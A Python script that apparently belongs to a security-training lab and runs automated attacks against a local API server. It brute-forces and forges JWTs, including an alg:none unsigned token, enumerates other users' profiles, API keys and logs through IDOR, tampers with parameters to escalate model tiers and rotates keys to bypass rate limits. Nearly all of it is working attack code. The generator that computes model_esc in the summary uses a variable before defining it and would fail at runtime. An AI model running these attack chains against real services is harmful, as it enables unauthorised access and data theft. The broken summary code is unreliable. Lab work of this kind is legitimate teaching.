# attack_simulator.py
# Full automated API attack simulation for Lab D
# Chains all four attack categories against the live API server
# FinanceAI Corp — Day 03 Lab D — API Security Lab
# MITRE ATLAS: AML.T0045 | OWASP LLM09

import httpx
import asyncio
import json
import time

API_BASE = "http://localhost:8000"

# ── Known API keys (extracted from documentation / default config) ────────────
API_KEYS = {
    "alice_basic":    "ak-basic-alice-001",
    "bob_premium":    "ak-prem-bob-002",
    "carol_enterprise": "ak-ent-carol-003",
}


# ── Helper: authenticate and get token ───────────────────────────────────────
def get_token(api_key: str) -> str | None:
    try:
        r = httpx.post(f"{API_BASE}/auth/login", json={"api_key": api_key}, timeout=10.0)
        return r.json().get("access_token") if r.status_code == 200 else None
    except Exception as e:
        print(f"    [ERROR] Auth failed: {e}")
        return None


# ─────────────────────────────────────────────────────────────────────────────
# ATTACK CATEGORY 1: JWT Authentication Attacks
# ─────────────────────────────────────────────────────────────────────────────

def run_jwt_attacks() -> dict:
    """Test JWT decode, brute force, forge, and alg:none attacks."""
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  ATTACK CAT 1: JWT Authentication Attacks               │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {}

    # Step 1: Obtain a legitimate token
    token = get_token(API_KEYS["alice_basic"])
    if not token:
        print("    [ERROR] Cannot get token — is the server running?")
        return {}
    print(f"    [1.1] Got legitimate token for alice: ...{token[-20:]}")

    # Step 2: Decode without secret (JWT payload is base64, not encrypted)
    from jwt_forge_tool import decode_jwt_payload, brute_force_jwt_secret, \
                               forge_jwt, forge_jwt_alg_none

    decoded = decode_jwt_payload(token)
    print(f"    [1.2] JWT decoded — role: {decoded['payload'].get('role')}, "
          f"tier: {decoded['payload'].get('tier')}")
    results["jwt_decoded"] = True

    # Step 3: Brute-force secret
    secret = brute_force_jwt_secret(token)
    if secret:
        print(f"    [1.3] ✓ JWT secret found: '{secret}'")
        results["secret_found"] = secret

        # Step 4: Forge admin token with known secret
        forged = forge_jwt("user_001", "alice", "admin", "enterprise", secret)
        r = httpx.get(f"{API_BASE}/admin/users",
                      headers={"Authorization": f"Bearer {forged}"}, timeout=8.0)
        admin_access = r.status_code == 200
        print(f"    [1.4] Forged admin token → /admin/users: "
              f"{'✓ ADMIN ACCESS GRANTED' if admin_access else '✗ blocked'}")
        results["forged_admin_access"] = admin_access
    else:
        print("    [1.3] Secret not found in wordlist")

    # Step 5: Alg:none attack
    alg_none = forge_jwt_alg_none("user_001", "alice_evil", "admin", "enterprise")
    r = httpx.get(f"{API_BASE}/users/me",
                  headers={"Authorization": f"Bearer {alg_none}"}, timeout=8.0)
    alg_none_ok = r.status_code == 200
    print(f"    [1.5] Alg:none unsigned token → /users/me: "
          f"{'✓ ACCEPTED (server is vulnerable)' if alg_none_ok else '✗ rejected'}")
    results["alg_none_accepted"] = alg_none_ok

    return results


# ─────────────────────────────────────────────────────────────────────────────
# ATTACK CATEGORY 2: IDOR — Broken Object Level Authorisation
# ─────────────────────────────────────────────────────────────────────────────

def run_idor_attacks() -> dict:
    """Test IDOR on user profiles and query logs."""
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  ATTACK CAT 2: IDOR / Broken Access Control             │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {"user_idor": [], "log_idor": []}

    token = get_token(API_KEYS["alice_basic"])
    if not token:
        print("    [ERROR] Auth failed")
        return results
    headers = {"Authorization": f"Bearer {token}"}

    # Enumerate user profiles — alice (user_001) accessing other users
    print(f"\n    [2.1] IDOR on /users/{{user_id}} (authenticated as alice/user_001)")
    for uid in ["user_001", "user_002", "user_003", "user_004"]:
        try:
            r = httpx.get(f"{API_BASE}/users/{uid}", headers=headers, timeout=8.0)
            if r.status_code == 200:
                d = r.json()
                idor = uid != "user_001"
                print(f"    {'⚠ IDOR' if idor else '  own '} {uid}: username={d.get('username')}, "
                      f"role={d.get('role')}, api_key={d.get('api_key')}")
                results["user_idor"].append({"uid": uid, "idor": idor, "data": d})
        except Exception as e:
            print(f"    Error accessing {uid}: {e}")

    # Enumerate query logs — alice accessing other users' logs
    print(f"\n    [2.2] IDOR on /logs/{{log_id}} (authenticated as alice/user_001)")
    for log_id in ["log_001", "log_002", "log_003", "log_004", "log_005"]:
        try:
            r = httpx.get(f"{API_BASE}/logs/{log_id}", headers=headers, timeout=8.0)
            if r.status_code == 200:
                d = r.json()
                idor = d.get("user_id") != "user_001"
                print(f"    {'⚠ IDOR' if idor else '  own '} {log_id}: owner={d.get('user_id')}, "
                      f"query='{d.get('query','')[:45]}'")
                results["log_idor"].append({"log_id": log_id, "idor": idor, "data": d})
        except Exception as e:
            print(f"    Error accessing {log_id}: {e}")

    user_idor_count = sum(1 for r in results["user_idor"] if r["idor"])
    log_idor_count  = sum(1 for r in results["log_idor"]  if r["idor"])
    print(f"\n    Summary: {user_idor_count} user profile IDOR, {log_idor_count} log IDOR")
    return results


# ─────────────────────────────────────────────────────────────────────────────
# ATTACK CATEGORY 3: Model Privilege Escalation
# ─────────────────────────────────────────────────────────────────────────────

def run_model_escalation_attacks() -> dict:
    """Test model access control bypass — basic user requesting enterprise models."""
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  ATTACK CAT 3: Model Privilege Escalation               │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {}

    token = get_token(API_KEYS["alice_basic"])
    if not token:
        print("    [ERROR] Auth failed")
        return results
    headers = {"Authorization": f"Bearer {token}"}

    print(f"\n    [3.1] alice (basic tier, allowed: gpt-3.5-turbo) requesting premium/enterprise models")

    for model in ["gpt-3.5-turbo", "gpt-4", "gpt-4o", "gpt-4-turbo"]:
        try:
            r = httpx.post(
                f"{API_BASE}/ai/query",
                headers=headers,
                json={"prompt": "Test escalation", "model": model},
                timeout=10.0,
            )
            data = r.json()
            if r.status_code == 200:
                print(f"    ✓ {model:<20} → 200 OK — model used: {data.get('model_used')}")
                results[model] = "allowed"
            elif r.status_code == 403:
                detail = data.get("detail", "")[:80]
                # Note if error leaks info about other tiers
                info_leak = "gpt-4" in detail.lower() or "enterprise" in detail.lower()
                leak_note = " ⚠ error leaks tier info" if info_leak else ""
                print(f"    ✗ {model:<20} → 403 Forbidden{leak_note}")
                results[model] = "blocked"
            elif r.status_code == 429:
                print(f"    ⏱ {model:<20} → 429 Rate limited")
                results[model] = "rate_limited"
        except Exception as e:
            print(f"    ! {model:<20} → Error: {e}")

    # Parameter tampering: supply user_id of a different user
    print(f"\n    [3.2] Parameter tampering — override user_id in request body")
    for target_uid in ["user_002", "user_003"]:
        try:
            r = httpx.post(
                f"{API_BASE}/ai/query",
                headers=headers,
                json={"prompt": "Test parameter tamper", "model": "gpt-3.5-turbo",
                      "user_id": target_uid},
                timeout=10.0,
            )
            if r.status_code == 200:
                d = r.json()
                effective = d.get("user_id", "N/A")
                tampered  = effective == target_uid
                print(f"    {'⚠ TAMPERED' if tampered else '  blocked '} "
                      f"Requested user_id={target_uid}, effective user_id={effective}")
                results[f"param_tamper_{target_uid}"] = effective
        except Exception as e:
            print(f"    ! Error: {e}")

    return results


# ─────────────────────────────────────────────────────────────────────────────
# ATTACK CATEGORY 4: Token Abuse & Rate Limit Bypass
# ─────────────────────────────────────────────────────────────────────────────

async def run_token_and_rate_attacks() -> dict:
    """Test token abuse and rate limit bypass techniques."""
    print("\n  ┌─────────────────────────────────────────────────────────┐")
    print("  │  ATTACK CAT 4: Token Abuse & Rate Limit Bypass          │")
    print("  └─────────────────────────────────────────────────────────┘")
    results = {}

    # Test 4.1: Disabled user's API key
    print(f"\n    [4.1] Attempting login with disabled user's key (dave/user_004)")
    try:
        r = httpx.post(f"{API_BASE}/auth/login",
                       json={"api_key": "ak-basic-dave-004"}, timeout=8.0)
        print(f"    Response: {r.status_code} — {r.json().get('detail', r.json())}")
        results["disabled_user_login"] = r.status_code
    except Exception as e:
        print(f"    Error: {e}")

    # Test 4.2: Rate limit bypass with key rotation
    print(f"\n    [4.2] Rate limit bypass — rotating API keys")
    key_success = {}
    for key_name, api_key in API_KEYS.items():
        token = get_token(api_key)
        if not token:
            continue
        ok = 0
        async with httpx.AsyncClient() as client:
            for i in range(4):
                r = await client.post(
                    f"{API_BASE}/ai/query",
                    headers={"Authorization": f"Bearer {token}"},
                    json={"prompt": f"Rate limit test {i+1}", "model": "gpt-3.5-turbo"},
                    timeout=10.0,
                )
                if r.status_code == 200:
                    ok += 1
                await asyncio.sleep(0.05)
        key_success[key_name] = ok
        print(f"    Key {api_key[:25]}: {ok}/4 requests succeeded")

    total_bypass = sum(key_success.values())
    print(f"    Total with key rotation: {total_bypass} requests "
          f"(would be {min(len(API_KEYS)*4, 10)} under single-key limit)")
    results["rate_limit_bypass"] = key_success

    return results


# ─────────────────────────────────────────────────────────────────────────────
# Full Simulation Runner
# ─────────────────────────────────────────────────────────────────────────────

async def run_full_simulation():
    print("\n" + "=" * 65)
    print("  API SECURITY ATTACK SIMULATION — FinanceAI Corp")
    print("  Day 03 — Lab D | MITRE ATLAS: AML.T0045 | OWASP LLM09")
    print("=" * 65)

    # Check server health
    try:
        r = httpx.get(f"{API_BASE}/health", timeout=5.0)
        print(f"\n  Server status: {r.json()}")
    except Exception:
        print(f"\n  [ERROR] Cannot reach API at {API_BASE}")
        print(f"  Make sure:  uvicorn api_server:app --host 0.0.0.0 --port 8000")
        return

    # Run all attack categories
    jwt_results  = run_jwt_attacks()
    idor_results = run_idor_attacks()
    model_results = run_model_escalation_attacks()
    rate_results = await run_token_and_rate_attacks()

    # Summary
    print("\n" + "=" * 65)
    print("  SIMULATION COMPLETE — SUMMARY REPORT")
    print("=" * 65)

    jwt_secret_found  = bool(jwt_results.get("secret_found"))
    jwt_admin_access  = jwt_results.get("forged_admin_access", False)
    alg_none_accepted = jwt_results.get("alg_none_accepted", False)
    user_idor_hits    = sum(1 for r in idor_results.get("user_idor", []) if r.get("idor"))
    log_idor_hits     = sum(1 for r in idor_results.get("log_idor",  []) if r.get("idor"))
    model_esc         = sum(1 for v in model_results.values() if v == "allowed"
                            and k not in ("gpt-3.5-turbo",)
                            for k, v in model_results.items() if k != "gpt-3.5-turbo")

    print(f"  JWT secret brute-forced  : {'✓ YES — ' + jwt_results.get('secret_found', '') if jwt_secret_found else '✗ No'}")
    print(f"  Forged admin token works : {'✓ YES' if jwt_admin_access else '✗ No'}")
    print(f"  Alg:none attack accepted : {'✓ YES — server is vulnerable' if alg_none_accepted else '✗ No'}")
    print(f"  User profile IDOR hits   : {user_idor_hits}")
    print(f"  Query log IDOR hits      : {log_idor_hits}")
    print()
    print(f"  All events logged to Splunk index: ai_security")
    print(f"  Search: index=ai_security lab=Day03-LabD-APISecurity")
    print("=" * 65)


if __name__ == "__main__":
    asyncio.run(run_full_simulation())
